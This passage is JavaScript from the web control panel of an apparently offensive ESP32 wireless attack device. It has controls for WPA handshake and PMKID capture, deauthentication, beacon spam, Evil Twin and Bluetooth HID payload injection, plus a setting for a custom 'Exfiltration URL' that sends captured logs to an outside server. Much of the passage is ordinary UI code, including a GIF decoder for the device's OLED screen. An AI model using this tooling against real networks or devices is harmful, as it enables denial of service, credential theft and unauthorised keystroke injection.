        if (beaconWrap) beaconWrap.style.display = (attack_type === AttackTypeEnum.ATTACK_TYPE_BEACON_SPAM) ? "block" : "none";
        if (simpleWrap) simpleWrap.style.display = (attack_type === AttackTypeEnum.ATTACK_TYPE_BEACON_SPAM) ? "none"  : "block";
        if (btControls) btControls.style.display = "none";
    }

    switchTab("attack");
}

/* ── Error helpers ───────────────────────────────── */
function showError(msg) {
    var el = document.getElementById("errors");
    el.textContent = msg;
    el.style.display = "block";
}

function hideError() {
    var el = document.getElementById("errors");
    el.style.display = "none";
}

/* ── Dialog ──────────────────────────────────────── */
function showDialog(msg) {
    document.getElementById("dialog-msg").textContent = msg;
    document.getElementById("dialog-overlay").classList.remove("hidden");
}

function closeDialog() {
    document.getElementById("dialog-overlay").classList.add("hidden");
}

/* ── BT Payload helpers ────────────────────────────── */
function setBtPayload(payload) {
    fetch('/bt-payload-set', { method: 'POST', body: String(payload) })
    .then(function (response) {
        if (response.ok) showDialog("BT Payload changed to " + payload + ". Will take effect on next connection.");
        else             showError("Failed to set payload.");
    })
    .catch(function (err) { showError("Network error: " + err); });
}

function setBtPayloadAndRun(payload) {
    fetch('/bt-payload-set', { method: 'POST', body: String(payload) })
    .then(function (res) {
        if (res.ok) return fetch('/bt-payload-run', { method: 'POST' });
        throw new Error("Failed to set payload");
    })
    .then(function () { showDialog("Payload " + payload + " executed successfully."); })
    .catch(function (err) { showError("Error: " + err); });
}

function runBtPayloadAgain() {
    fetch('/bt-payload-run', { method: 'POST' })
    .then(function (res) {
        if (res.ok) showDialog("Re-running payload…");
        else        showError("Could not re-run payload.");
    })
    .catch(function (err) { showError("Network error: " + err); });
}

function startBtStatusPoll() {
    if (btStatusTimer) return;
    btStatusTimer = setInterval(updateBtStatus, 2000);
}

function stopBtStatusPoll() {
    if (btStatusTimer) { clearInterval(btStatusTimer); btStatusTimer = null; }
}

function updateBtStatus() {
    fetch('http://192.168.4.1/bt-status')
    .then(function (r) { return r.json(); })
    .then(function (data) {
        var statusEl = document.getElementById("bt-connection-info");
        var buttons  = document.querySelectorAll(".bt-payload-btn");
        if (!statusEl) return;
        if (data.connected) {
            statusEl.textContent = "Connected: " + data.name + " (" + data.mac + ")";
            statusEl.className   = "bt-info-connected";
        } else {
            statusEl.textContent = "Waiting for Bluetooth connection…";
            statusEl.className   = "";
        }
        buttons.forEach(function (btn) {
            btn.disabled      = data.busy || !data.connected;
            btn.style.opacity = (data.busy || !data.connected) ? "0.38" : "1";
        });
    })
    .catch(function () {});
}

/* ── Settings ────────────────────────────────────── */
function saveSettings() {
    var ssid = document.getElementById('ap-ssid').value.trim();
    var pass = document.getElementById('ap-pass').value;

    if (ssid.length < 1 || pass.length < 8) {
        showDialog("SSID cannot be empty and password must be at least 8 characters.");
        return;
    }
    if (!confirm("The device will restart. You will need to reconnect to the new network.")) return;

    fetch('/save_settings', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'ssid=' + encodeURIComponent(ssid) + '&pass=' + encodeURIComponent(pass)
    })
    .then(function (response) {
        if (response.ok) showDialog("Settings saved. Reconnect to the new network after the device reboots.");
        else             showDialog("Failed to save settings. Please try again.");
    })
    .catch(function () {
        showDialog("Network error — the ESP32 may already be restarting.");
    });
}

/* ── Custom log URL ──────────────────────────────── */
function toggleCustomUrl() {
    var checkbox = document.getElementById("use-custom-url");
    var row      = document.getElementById("custom-url-row");
    row.style.display = checkbox.checked ? "block" : "none";
    if (!checkbox.checked) {
        fetch('/set-log-url', { method: 'POST', body: 'http://192.168.4.1/log' });
    } else {
        fetch('/get-log-url')
        .then(function (r) { return r.json(); })
        .then(function (data) {
            if (data.url && data.url !== 'http://192.168.4.1/log') {
                document.getElementById("custom-url").value = data.url;
            }
        })
        .catch(function () {});
    }
}

function saveCustomUrl() {
    var url = document.getElementById("custom-url").value.trim();
    if (!url) { showDialog("Please enter a valid URL."); return; }
    if (!url.startsWith("http://") && !url.startsWith("https://")) {
        showDialog("URL must start with http:// or https://"); return;
    }
    fetch('/set-log-url', { method: 'POST', body: url })
    .then(function () { showDialog("Exfiltration URL saved."); })
    .catch(function () { showError("Failed to save URL."); });
}

function loadCurrentUrl() {
    fetch('/get-log-url')
    .then(function (r) { return r.json(); })
    .then(function (data) {
        if (data.url && data.url !== 'http://192.168.4.1/log') {
            document.getElementById("use-custom-url").checked       = true;
            document.getElementById("custom-url").value             = data.url;
            document.getElementById("custom-url-row").style.display = "block";
        } else {
            document.getElementById("use-custom-url").checked       = false;
            document.getElementById("custom-url-row").style.display   = "none";
        }
    })
    .catch(function () {});
}

/* ── Copy helper ─────────────────────────────────── */
function copyText(elemId, btn) {
    var text = document.getElementById(elemId).textContent;
    if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(text).then(function () {
            var orig = btn.textContent;
            btn.textContent = "Copied!";
            setTimeout(function () { btn.textContent = orig; }, 1500);
        });
    } else {
        var ta = document.createElement("textarea");
        ta.value = text;
        ta.style.cssText = "position:fixed;opacity:0;";
        document.body.appendChild(ta);
        ta.select();
        document.execCommand("copy");
        document.body.removeChild(ta);
        var orig = btn.textContent;
        btn.textContent = "Copied!";
        setTimeout(function () { btn.textContent = orig; }, 1500);
    }
}

/* ── Utilities ───────────────────────────────────── */
function uint8ToHex(b) { return ("00" + b.toString(16)).slice(-2); }

function escapeHtml(s) {
    return String(s)
    .replace(/&/g,  "&amp;")
    .replace(/</g,  "&lt;")
    .replace(/>/g,  "&gt;")
    .replace(/"/g,  "&quot;");
}

function attackTypeName(t) {
    switch (t) {
        case AttackTypeEnum.ATTACK_TYPE_PASSIVE:     return "Passive Capture";
        case AttackTypeEnum.ATTACK_TYPE_HANDSHAKE:   return "WPA Handshake Capture";
        case AttackTypeEnum.ATTACK_TYPE_PMKID:       return "Clientless PMKID";
        case AttackTypeEnum.ATTACK_TYPE_DOS:         return "Deauthentication (DoS)";
        case AttackTypeEnum.ATTACK_TYPE_BEACON_SPAM: return "Beacon Spam";
        case AttackTypeEnum.ATTACK_TYPE_PROBE:       return "Ghost Mode (Probe Spam)";
        case AttackTypeEnum.ATTACK_TYPE_EVIL_TWIN:   return "Evil Twin";
        case AttackTypeEnum.ATTACK_TYPE_BT_SPAM:     return "BLE Spam";
        case AttackTypeEnum.ATTACK_TYPE_CLONE:       return "Super Clone";
        case AttackTypeEnum.ATTACK_TYPE_BT_PAYLOAD:  return "BT Payload (HID)";
        default: return "Unknown (" + t + ")";
    }
}


function startBackgroundFx() {
    if (window.matchMedia && window.matchMedia("(prefers-reduced-motion: reduce)").matches) return;

    /* boot splash */
    var splash = document.getElementById("boot-splash");
    var log    = document.getElementById("boot-log");
    if (splash) {
        var bootLines = [
            "HYDRA-ESP BIOS v1.1.3",
            "> mounting /dev/radio ......... OK",
            "> loading attack modules ...... OK",
            "> checking authorisation .... YOU",
            "> interface ready_"
        ];
        var bi = 0, bootDone = false;
        function bootFinish() {
            if (bootDone) return;
            bootDone = true;
            splash.style.opacity = "0";
            setTimeout(function () { if (splash.parentNode) splash.parentNode.removeChild(splash); }, 450);
        }
        splash.addEventListener("click", bootFinish);
        (function bootStep() {
            if (bootDone) return;
            if (bi < bootLines.length) {
                log.textContent += (bi ? "\n" : "") + bootLines[bi++];
                setTimeout(bootStep, 180);
            } else {
                setTimeout(bootFinish, 350);
            }
        })();
    }

    var cv = document.getElementById("bg-fx");
    if (!cv) return;
    var ctx = cv.getContext("2d");
    var chars = "01<>/{}$#=+*".split(""), drops = [], cols = 0;
    function sizeFx() {
        cv.width  = window.innerWidth;
        cv.height = window.innerHeight;
        cols = Math.floor(cv.width / 22);
        drops = [];
        for (var i = 0; i < cols; i++) drops[i] = Math.random() * -60;
    }
    sizeFx();
    window.addEventListener("resize", sizeFx);
    var tick = 0;
    (function frame() {
        tick++;
        if (tick % 4 === 0) {
            ctx.fillStyle = "rgba(5,7,10,0.16)";
            ctx.fillRect(0, 0, cv.width, cv.height);
            ctx.font = "14px 'IBM Plex Mono', monospace";
            for (var i = 0; i < cols; i++) {
                ctx.fillStyle = Math.random() < 0.025 ? "rgba(0,255,157,0.85)" : "rgba(0,255,157,0.18)";
                ctx.fillText(chars[Math.random() * chars.length | 0], i * 22, drops[i] * 22);
                if (drops[i] * 22 > cv.height && Math.random() > 0.976) drops[i] = 0;
                drops[i]++;
            }
        }
        requestAnimationFrame(frame);
    })();
}

/* ── OLED Display & Pure-JS GIF-to-1bit Converter ── */
var oledRawFrames    = [];
var oledAnimBlob     = null;
var oledPreviewTimer = null;
var oledPreviewIdx   = 0;
var oledSpiffsFree   = 180000;

function loadOledStatus() {
    fetch("/oled/status")
        .then(function (r) { return r.json(); })
        .then(function (d) {
            var sel = document.getElementById("oled-mode");
            if (sel && typeof d.mode === "number") sel.value = String(d.mode);
            if (typeof d.spiffs_free === "number") oledSpiffsFree = d.spiffs_free;
            var info = document.getElementById("oled-gif-info");
            if (info && !oledRawFrames.length) {
                if (d.has_gif) {
                    info.textContent = "Installed: " + d.frames + " frames (" +
                        (d.gif_size / 1024).toFixed(1) + " KB) · Free flash: " +
                        (oledSpiffsFree / 1024).toFixed(0) + " KB";
                } else {
                    info.textContent = "No custom GIF installed · Free flash: " +
                        (oledSpiffsFree / 1024).toFixed(0) + " KB";
                }
            }
        })
        .catch(function () {});
}

function saveOledMode() {
    var sel = document.getElementById("oled-mode");
    if (!sel) return;
    fetch("/oled/mode", {
        method: "POST",
        headers: { "Content-Type": "application/x-www-form-urlencoded" },
        body: "mode=" + encodeURIComponent(sel.value)
    }).catch(function () {});
}

function decodeGifToFrames(buf) {
    var u8 = new Uint8Array(buf);
    if (u8.length < 14 || String.fromCharCode(u8[0], u8[1], u8[2]) !== "GIF") {
        throw new Error("Not a valid GIF file");
    }
    var pos = 6;
    var gW = u8[pos] | (u8[pos + 1] << 8);
    var gH = u8[pos + 2] | (u8[pos + 3] << 8);
    var packed = u8[pos + 4];
    var bgIdx = u8[pos + 5];
    pos += 7;

    var gct = null;
    if (packed & 0x80) {
        var gctLen = 1 << ((packed & 0x07) + 1);
        gct = u8.slice(pos, pos + gctLen * 3);
        pos += gctLen * 3;
    }

    var compCanvas = document.createElement("canvas");
    compCanvas.width = gW;
    compCanvas.height = gH;
    var compCtx = compCanvas.getContext("2d");

    var frames = [];
    var delayMs = 100;
    var transIdx = -1;
    var disposal = 0;

    function readSubBlocks() {
        var out = [];
        while (pos < u8.length) {
            var sz = u8[pos++];
            if (sz === 0) break;
            for (var i = 0; i < sz && pos < u8.length; i++) out.push(u8[pos++]);
        }
        return new Uint8Array(out);
    }

    function lzwDecode(minCodeSize, data, pixelCount) {
        var clearCode = 1 << minCodeSize;
        var eoiCode = clearCode + 1;
        var codeSize = minCodeSize + 1;
        var nextCode = eoiCode + 1;
        var dict = new Array(4096);
        var out = new Uint8Array(pixelCount);
        var outIdx = 0;

        function resetDict() {
            for (var i = 0; i < clearCode; i++) dict[i] = [i];
            dict[clearCode] = [];
            dict[eoiCode] = [];
            codeSize = minCodeSize + 1;
            nextCode = eoiCode + 1;
        }
        resetDict();

        var bitPos = 0;
        function readCode() {
            var c = 0;
            for (var b = 0; b < codeSize; b++) {
                var byteIdx = bitPos >> 3;
                if (byteIdx >= data.length) return eoiCode;
                if (data[byteIdx] & (1 << (bitPos & 7))) c |= (1 << b);
                bitPos++;
            }
            return c;
        }

        var prev = null;
        while (outIdx < pixelCount) {
            var code = readCode();
            if (code === clearCode) {
                resetDict();
                prev = null;
                continue;
            }
            if (code === eoiCode) break;

            var entry;
            if (code < nextCode && dict[code]) {
                entry = dict[code];
            } else if (code === nextCode && prev) {
                entry = prev.concat(prev[0]);
            } else {
                break;
            }

            for (var i = 0; i < entry.length && outIdx < pixelCount; i++) {
                out[outIdx++] = entry[i];
            }
            if (prev && nextCode < 4096) {
                dict[nextCode++] = prev.concat(entry[0]);
                if (nextCode === (1 << codeSize) && codeSize < 12) codeSize++;
            }
            prev = entry;
        }
        return out;
    }

    while (pos < u8.length) {
        var block = u8[pos++];
        if (block === 0x3B) break;
        if (block === 0x21) {
            var label = u8[pos++];
            if (label === 0xF9) {
                pos++; /* block size (4) */
                var gcPacked = u8[pos++];
                disposal = (gcPacked >> 2) & 0x07;
                delayMs = (u8[pos] | (u8[pos + 1] << 8)) * 10;
                pos += 2;
                transIdx = (gcPacked & 0x01) ? u8[pos] : -1;
                pos++;
                pos++; /* terminator */
            } else {
                readSubBlocks();
            }
        } else if (block === 0x2C) {
            var iX = u8[pos] | (u8[pos + 1] << 8);
            var iY = u8[pos + 2] | (u8[pos + 3] << 8);
            var iW = u8[pos + 4] | (u8[pos + 5] << 8);
            var iH = u8[pos + 6] | (u8[pos + 7] << 8);
            var iPacked = u8[pos + 8];
            pos += 9;

            var ct = gct;
            if (iPacked & 0x80) {
                var lctLen = 1 << ((iPacked & 0x07) + 1);
                ct = u8.slice(pos, pos + lctLen * 3);
                pos += lctLen * 3;
            }
            var minCode = u8[pos++];
            var rawData = readSubBlocks();
            var indices = lzwDecode(minCode, rawData, iW * iH);

            var prevSnap = (disposal === 3) ? compCtx.getImageData(0, 0, gW, gH) : null;
            var imgData = compCtx.getImageData(iX, iY, iW, iH);
            var px = imgData.data;
            var interlace = (iPacked & 0x40) !== 0;

            var rowMap = null;
            if (interlace) {
                rowMap = new Int32Array(iH);
                var rIdx = 0;
                var starts = [0, 4, 2, 1], steps = [8, 8, 4, 2];
                for (var p = 0; p < 4; p++) {
                    for (var y = starts[p]; y < iH; y += steps[p]) rowMap[rIdx++] = y;
                }
            }

            for (var sy = 0; sy < iH; sy++) {
                var dy = interlace ? rowMap[sy] : sy;
                for (var sx = 0; sx < iW; sx++) {
                    var cIdx = indices[sy * iW + sx];
                    if (cIdx === transIdx) continue;
                    var o = (dy * iW + sx) * 4;
                    if (ct && cIdx * 3 + 2 < ct.length) {
                        px[o]     = ct[cIdx * 3];
                        px[o + 1] = ct[cIdx * 3 + 1];
                        px[o + 2] = ct[cIdx * 3 + 2];
                        px[o + 3] = 255;
                    }
                }
            }
            compCtx.putImageData(imgData, iX, iY);

            /* Scale to 128x64 preserving aspect ratio, centered on black */
            var sc = document.createElement("canvas");
            sc.width = 128;
            sc.height = 64;
            var sctx = sc.getContext("2d");
            sctx.fillStyle = "#000";
            sctx.fillRect(0, 0, 128, 64);
            var scale = Math.min(128 / gW, 64 / gH);
            var dw = Math.round(gW * scale);
            var dh = Math.round(gH * scale);
            var dx = Math.floor((128 - dw) / 2);
            var dy2 = Math.floor((64 - dh) / 2);
            sctx.drawImage(compCanvas, 0, 0, gW, gH, dx, dy2, dw, dh);

            frames.push({
                rgba: sctx.getImageData(0, 0, 128, 64).data,
                delay: Math.max(40, Math.min(2000, delayMs || 100))
            });

            if (disposal === 2) {
                compCtx.clearRect(iX, iY, iW, iH);
            } else if (disposal === 3 && prevSnap) {
                compCtx.putImageData(prevSnap, 0, 0);
            }
            delayMs = 100;
            transIdx = -1;
            disposal = 0;
        } else {
            break;
        }
    }
    return frames;
}

function onOledGifSelected(input) {
    if (!input.files || !input.files[0]) return;
    var file = input.files[0];
    var reader = new FileReader();
    reader.onload = function (e) {
        try {
            oledRawFrames = decodeGifToFrames(e.target.result);
            if (!oledRawFrames.length) throw new Error("No frames found");
            reprocessOledGif();
        } catch (err) {
            oledRawFrames = [];
            oledAnimBlob = null;
            document.getElementById("oled-upload-btn").disabled = true;
            document.getElementById("oled-gif-info").textContent = "Error: " + err.message;
        }
    };
    reader.readAsArrayBuffer(file);
}

function reprocessOledGif() {
    if (!oledRawFrames.length) return;
    var dither = document.getElementById("oled-dither").checked;
    var invert = document.getElementById("oled-invert").checked;
    var thresh = parseInt(document.getElementById("oled-thresh").value, 10) || 128;

    /* Cap frame count if needed to fit SPIFFS free space */
    var maxFrames = Math.max(1, Math.min(240, Math.floor((oledSpiffsFree - 2048) / 1026)));
    var step = oledRawFrames.length > maxFrames ? (oledRawFrames.length / maxFrames) : 1;

    var packedFrames = [];
    for (var fi = 0; fi < oledRawFrames.length && packedFrames.length < maxFrames; fi += step) {
        var src = oledRawFrames[Math.floor(fi)];
        var gray = new Float32Array(128 * 64);
        for (var i = 0; i < 128 * 64; i++) {
            var o = i * 4;
            var lum = 0.299 * src.rgba[o] + 0.587 * src.rgba[o + 1] + 0.114 * src.rgba[o + 2];
            gray[i] = invert ? (255 - lum) : lum;
        }

        var xbm = new Uint8Array(1024);
        for (var y = 0; y < 64; y++) {
            for (var x = 0; x < 128; x++) {
                var idx = y * 128 + x;
                var oldP = gray[idx];
                var newP = oldP >= thresh ? 255 : 0;
                if (newP === 255) {
                    xbm[y * 16 + (x >> 3)] |= (1 << (x & 7));
                }
                if (dither) {
                    var err = oldP - newP;
                    if (x + 1 < 128)               gray[idx + 1]   += err * 7 / 16;
                    if (y + 1 < 64 && x > 0)       gray[idx + 127] += err * 3 / 16;
                    if (y + 1 < 64)                gray[idx + 128] += err * 5 / 16;
                    if (y + 1 < 64 && x + 1 < 128) gray[idx + 129] += err * 1 / 16;
                }
            }
        }
        packedFrames.push({ delay: Math.round(src.delay * step), xbm: xbm });
    }

    var totalBytes = 12 + packedFrames.length * 1026;
    var out = new Uint8Array(totalBytes);
    out[0] = 72; out[1] = 89; out[2] = 68; out[3] = 82; /* "HYDR" */
    out[4] = 1;  out[5] = 0;
    out[6] = 128; out[7] = 0;
    out[8] = 64;  out[9] = 0;
    out[10] = packedFrames.length & 0xFF;
    out[11] = (packedFrames.length >> 8) & 0xFF;

    var off = 12;
    for (var k = 0; k < packedFrames.length; k++) {
        var d = Math.max(30, Math.min(2000, packedFrames[k].delay));
        out[off++] = d & 0xFF;
        out[off++] = (d >> 8) & 0xFF;
        out.set(packedFrames[k].xbm, off);
        off += 1024;
    }

    oledAnimBlob = out;
    document.getElementById("oled-upload-btn").disabled = false;
    document.getElementById("oled-gif-info").textContent =
        packedFrames.length + " frames · " + (totalBytes / 1024).toFixed(1) + " KB";

    startOledPreview(packedFrames);
}

function startOledPreview(frames) {
    if (oledPreviewTimer) clearTimeout(oledPreviewTimer);
    var cv = document.getElementById("oled-preview");
    if (!cv || !frames.length) return;
    var ctx = cv.getContext("2d");
    oledPreviewIdx = 0;

    function tick() {
        var f = frames[oledPreviewIdx % frames.length];
        var img = ctx.createImageData(128, 64);
        for (var y = 0; y < 64; y++) {
            for (var x = 0; x < 128; x++) {
                var on = (f.xbm[y * 16 + (x >> 3)] & (1 << (x & 7))) !== 0;
                var o = (y * 128 + x) * 4;
                img.data[o]     = on ? 0   : 5;
                img.data[o + 1] = on ? 255 : 7;
                img.data[o + 2] = on ? 157 : 10;
                img.data[o + 3] = 255;
            }
        }
        ctx.putImageData(img, 0, 0);
        oledPreviewIdx = (oledPreviewIdx + 1) % frames.length;
        oledPreviewTimer = setTimeout(tick, f.delay);
    }
    tick();
}

function uploadOledGif() {
    if (!oledAnimBlob) return;
    var btn = document.getElementById("oled-upload-btn");
    var info = document.getElementById("oled-gif-info");
    btn.disabled = true;
    btn.textContent = "Uploading...";
    fetch("/oled/gif", {
        method: "POST",
        headers: { "Content-Type": "application/octet-stream" },
        body: oledAnimBlob
    })
    .then(function (r) {
        if (!r.ok) throw new Error("Upload failed (" + r.status + ")");
        return r.json();
    })
    .then(function () {
        btn.textContent = "Upload to OLED";
        btn.disabled = false;
        info.textContent = "Uploaded to OLED!";
        saveOledMode();
        loadOledStatus();
    })
    .catch(function (err) {
        btn.textContent = "Upload to OLED";
        btn.disabled = false;
        info.textContent = err.message;
    });
}

function deleteOledGif() {
    fetch("/oled/gif/delete", { method: "POST" })
        .then(function () {
            oledRawFrames = [];
            oledAnimBlob = null;
            if (oledPreviewTimer) clearTimeout(oledPreviewTimer);
            var cv = document.getElementById("oled-preview");
            if (cv) cv.getContext("2d").clearRect(0, 0, 128, 64);
            document.getElementById("oled-upload-btn").disabled = true;
            loadOledStatus();
        })
        .catch(function () {});
}
